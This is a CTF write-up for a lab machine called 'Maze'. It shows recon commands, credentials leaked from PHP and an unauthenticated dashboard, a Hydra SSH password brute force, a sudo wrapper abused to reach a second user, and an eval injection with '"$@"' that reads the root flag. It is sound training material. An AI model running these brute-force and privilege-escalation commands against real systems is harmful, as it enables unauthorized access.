# Maze — CTF Writeup

Full chain of exploitation, collected from the session. Two flags: user + root.

---

## Overview

| | |
|---|---|
| Target | 192.168.56.119 |
| OS | Alpine Linux (musl, GCC 15.2.0) |
| Ports | 22 (OpenSSH 10.3), 80 (Apache 2.4.67) |
| Attack path | Web leak → SSH user → sudo → SUID-behaviour binary → 2nd user → sudo eval injection → root |

---

## 1. Reconnaissance

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 192.168.56.119
```

```
PORT   STATE SERVICE  VERSION
22/tcp open  ssh      OpenSSH 10.3 (protocol 2.0)
80/tcp open  http     Apache httpd 2.4.67 ((Unix))
|_http-title: Maze \xE5\x86\x85\xE9\x83\xA8\xE7\xAE\xA1\xE7\x90\x86\xE7\xB3\xBB\xE7\xBB\x9F - \xE7\x99\xBB\xE5\xBD\x95
```

Only 22 and 80 open. The HTTP title says "Maze Internal Management System - Login". Quick directory brute force:

```bash
ffuf -u http://192.168.56.119/FUZZ -e .php -w directory-list-lowercase-2.3-medium.txt
```

```
index.php       [Status: 200, Size: 2574]
dashboard.php   [Status: 200, Size: 1572]
server-status   [Status: 403]
```

Two interesting pages. `dashboard.php` is reachable **without authentication** — the login page does a raw `302` redirect and never sets a session cookie, so the dashboard trusts anyone who reaches it.

---

## 2. Web — Credential Leak

`index.php` has the credentials hardcoded in plain PHP:

```php
// target credential configuration (Chinese comment)
$target_user = "admin";
$target_pass = "mexico";
...
if ($username === $target_user && $password === $target_pass) {
    header("Location: dashboard.php", true, 302);
    exit();
}
```

Login as `admin:mexico` — a 302 redirect lands on `dashboard.php`. But because no session is created, `dashboard.php` can be accessed directly by URL as well:

```
http://192.168.56.119/dashboard.php
```

![alt text](image.png)

The "Internal Broadcast" notice contains **the next-hop SSH credentials in plaintext**:

```
👉 SSH 凭据：baolong:jinhua
```

Trivially but importantly the notice box confirms the *intent* of the environment:

> 因近期遭受不明网络扫描，系统核心逻辑正在向 C 语言黑盒迁移。
> ("Due to recent unknown network scans, the core logic is being migrated to a C-language black box.")
> 为了后续信息审计，临时生成的后备堡垒机凭据如下：
> ("For later audit, temporary bastion-host credentials generated as follows:")

That "C-language black box" is foreshadowing for `parser_core`.

---

## 3. SSH as `baolong` → user.txt

```bash
ssh baolong@192.168.56.119    # password: jinhua
```

```
$ id
uid=1000(baolong) gid=1000(baolong)

$ ls
user.txt
$ cat user.txt
flag{user-3408c2a9ca636da4a40f054eea401fd9}
```

**User flag: `flag{user-3408c2a9ca636da4a40f054eea401fd9}`**

Now enumerate for privesc.

```bash
find / -perm -4000 -type f 2>/dev/null
```

```
/bin/umount
/bin/bbsuid                ← non-standard, execute-only (---s--x--x)
/bin/mount
/usr/bin/expiry /usr/bin/chsh /usr/bin/chage /usr/bin/passwd
/usr/bin/gpasswd /usr/bin/sudo /usr/bin/chfn
/usr/sbin/suexec
```

`/bin/bbsuid` is a **red herring** — execute-only multi-call binary that only prints:

```
bbsuid: Use --install to install symlinks
```

It was investigated but did not lead to the intended path. The real trail is under `/opt/internal`.

---

## 4. Escalation `baolong → chaojibaolong`

`baolong` notices `/opt/internal/parser_core`:

```bash
$ ls -la /opt/internal
-rwxr-x--- 1 root chaojibaolong 14152 May 28 2026 parser_core
```

Owned by group `chaojibaolong`, mode `rwx r-x ---` (no SUID), so `baolong` cannot even read it. Time to enumerate system users and crack weak passwords:

```bash
cat /etc/passwd
# root
# chaojibaolong:x:1001:1001::/home/chaojibaolong:/bin/bash
# chaojiwudilong:x:1002:1002::/home/chaojiwudilong:/bin/bash
```

Online brute force (SSH):

```bash
hydra -l chaojibaolong -P rockyou-75.txt ssh://192.168.56.119
```

```
[22][ssh] host: 192.168.56.119  login: chaojibaolong  password: love123
```

```bash
ssh chaojibaolong@192.168.56.119    # password: love123
```

Now part of the `chaojibaolong` group, so we can execute `parser_core` (but read permission is still denied — the file is 0710).

---

## 5. Escalation `chaojibaolong → chaojiwudilong`

`sudo -l` for `chaojibaolong`:

```
(chaojibaolong) may run:
    (ALL : ALL) NOPASSWD: /usr/local/bin/check_parser
```

`check_parser` is a small shell wrapper:

```sh
#!/bin/sh
if [ "$(id -u)" -ne 0 ]; then
    echo "syslog-rotate: general protection fault: permission denied." >&2
    exit 1
fi

if [ -z "$1" -a ! -f "$1" ]; then
    echo "Usage: $(basename $0) <target_spool_path> [--force-cron]"
    exit 1
fi

exec /opt/internal/parser_core "$@"
```

So `check_parser` just guarantees we run `parser_core` with **real UID 0**. On its own `parser_core` is a **musl-dynamically-linked binary** that demands root. Testing under `LD_PRELOAD` (spoofing `getuid`/`geteuid` to 0) revealed the actual behaviour. The relevant strings:

```
[!] Security Violation: Core parser must retain eUID 0.
[!] Parameter Error: Invalid cluster argument count.
[!] Compliance Error: Only *.log files are authorized.
[!] Path Restriction: Access denied.
[!] Error: Target log file not found.
[*] DevSecOps Emergency Notice: Switching context...
[*] Reading log file...
[+] Analysis completed successfully.
--debug    .log    /tmp/    chaojiwudilong    /bin/su
```

Notable facts:

* There is no `geteuid` import — the check is actually `getuid()`, the message about "eUID" is a lie / red herring (confirmed with LD_PRELOAD).
* When the target file **doesn't exist**, the flow falls back to *"Switching context..."*, which internally calls `execl("/bin/su", "su", "chaojiwudilong", NULL)`. This is the intended escalation.
* Because `check_parser` is invoked via `sudo` and the script checks `[ "$(id -u)" -ne 0 ]`, we get real root UID → `getuid()` returns 0 naturally (no LD_PRELOAD needed).

Exploit:

```bash
# Note: file must end with .log and live under /tmp, but must NOT exist yet
sudo /usr/local/bin/check_parser /tmp/nonexistent.log
```

The output shows:

```
[*] DevSecOps Emergency Notice: Switching context...
```

and we land as `chaojiwudilong`, without a password, because `su` is run as root so it doesn't ask anything:

```bash
$ id
uid=1002(chaojiwudilong) gid=1002(chaojiwudilong) groups=1002(chaojiwudilong)
```

---

## 6. Escalation `chaojiwudilong → root`

```
sudo -l
...
User chaojiwudilong may run:
    (root) NOPASSWD: /usr/local/bin/a.sh
```

Read the script:

```sh
#!/bin/sh
PATH=/usr/bin
cd /tmp
read CMD < <(head -n1 | tr -d "[A-Za-z0-9/]")
eval "$CMD"
```

Analysis:

1. Reads one line from stdin.
2. Runs `tr -d "[A-Za-z0-9/]"` — **deletes every alphanumeric character and every `/`**. In other words, only symbols remain.
3. `eval`s the result.

So we cannot directly feed `id`, `cat`, `sh`, etc. — all characters would vanish. But symbols `$`, `@`, `"`, `'`, `;`, `(`, `)`, `{}`, etc. survive. And shells expand `"$@"` at `eval`-time to the arguments that the script itself received — which come unmodified from `sudo`, giving us arbitrary content from `argv`.

The `PATH=/usr/bin` line is the other trap: it means commands like `sh` must be called by **absolute path** (`/bin/sh`, `/bin/cat`) — `sh` is not under `/usr/bin` on Alpine.

Working payloads:

```bash
# Proof of concept:
echo '$@' | sudo /usr/local/bin/a.sh id
# → uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)

# One-shot flag read:
echo '"$@"' | sudo /usr/local/bin/a.sh /bin/cat /root/root.txt
```

Why `"$@"` (with quotes)?

| stdin line | after `tr` | what `eval` sees | behaviour |
|---|---|---|---|
| `id`       | *(empty)* | `` | nothing |
| `$@`       | `$@`       | `$@`           | word-split — ok for single-word commands |
| `"$@"`     | `"$@"`     | `"$@"`         | preserves grouping — required for multi-word argv (e.g. `sh -c '...'`) |

Root flag:

```
flag{root-e0bf0dabcccb7d4519c0ad4b431aff16}
```

**Root flag: `flag{root-e0bf0dabcccb7d4519c0ad4b431aff16}`**

Optional interactive root shell:

```bash
sudo /usr/local/bin/a.sh /bin/bash
# then type at the prompt:
$@<Enter>
```

---

## 7. Summary chain

```
┌──────────────────────────────────────────────────────────────────────┐
│  baolong (SSH: jinhua)      → user.txt: flag{user-3408c2a9...}       │
│      ↓ weak password Hydra (love123)                                 │
│  chaojibaolong                                                        │
│      ↓ sudo NOPASSWD: /usr/local/bin/check_parser                    │
│      ↓ exec /opt/internal/parser_core "$@"                           │
│      ↓ parser_core: getuid=0 (via sudo) + nonexistent *.log in /tmp  │
│      ↓ "Switching context..." → execl("/bin/su","su","chaojiwudilong")│
│  chaojiwudilong                                                      │
│      ↓ sudo NOPASSWD: /usr/local/bin/a.sh                            │
│      ↓ tr -d "[A-Za-z0-9/]" → eval "$CMD"                            │
│      ↓ stdin contains "$@" → expands to our argv                      │
│  root → /root/root.txt: flag{root-e0bf0dab...}                       │
└──────────────────────────────────────────────────────────────────────┘
```

---

## 8. Flags

| Type | Value |
|---|---|
| user  | `flag{user-3408c2a9ca636da4a40f054eea401fd9}` |
| root  | `flag{root-e0bf0dabcccb7d4519c0ad4b431aff16}` |

---

## 9. Notes / Lessons

* **Web — no session.** `index.php` does a 302 without server-side auth state; `dashboard.php` is trusted just because it "wasn't reachable from the login page".
* **Assumed authentication ≠ real authentication.** The dashboard's internal notice was effectively a plaintext credential drop.
* **LD_PRELOAD is a debugging weapon, not just exploitation.** Spoofing `getuid`/`geteuid` revealed the real check was `getuid()` despite a misleading message, and hinted at the "fallback to su" branch.
* **Read `sudo -l` output carefully.** Both `chaojibaolong` and `chaojiwudilong` are *only* allowed to run a single specific file each time — the real pivot points.
* **Shell filtering games.** `tr -d "[A-Za-z0-9/]"` looks impossible at first glance, but **`$@`** is pure symbol — survives the filter and expands inside `eval` to attacker-controlled `argv`. Also `PATH=/usr/bin` forces absolute paths (`/bin/cat`, not `cat`).
* **`bbsuid` is a distractor.** Multi-call execute-only binary — nice trick, but not part of the intended chain.
* **Weak passwords matter.** `chaojibaolong:love123` was found by Hydra against rockyou — that's the pivot that got us into the group owning `parser_core`.

---

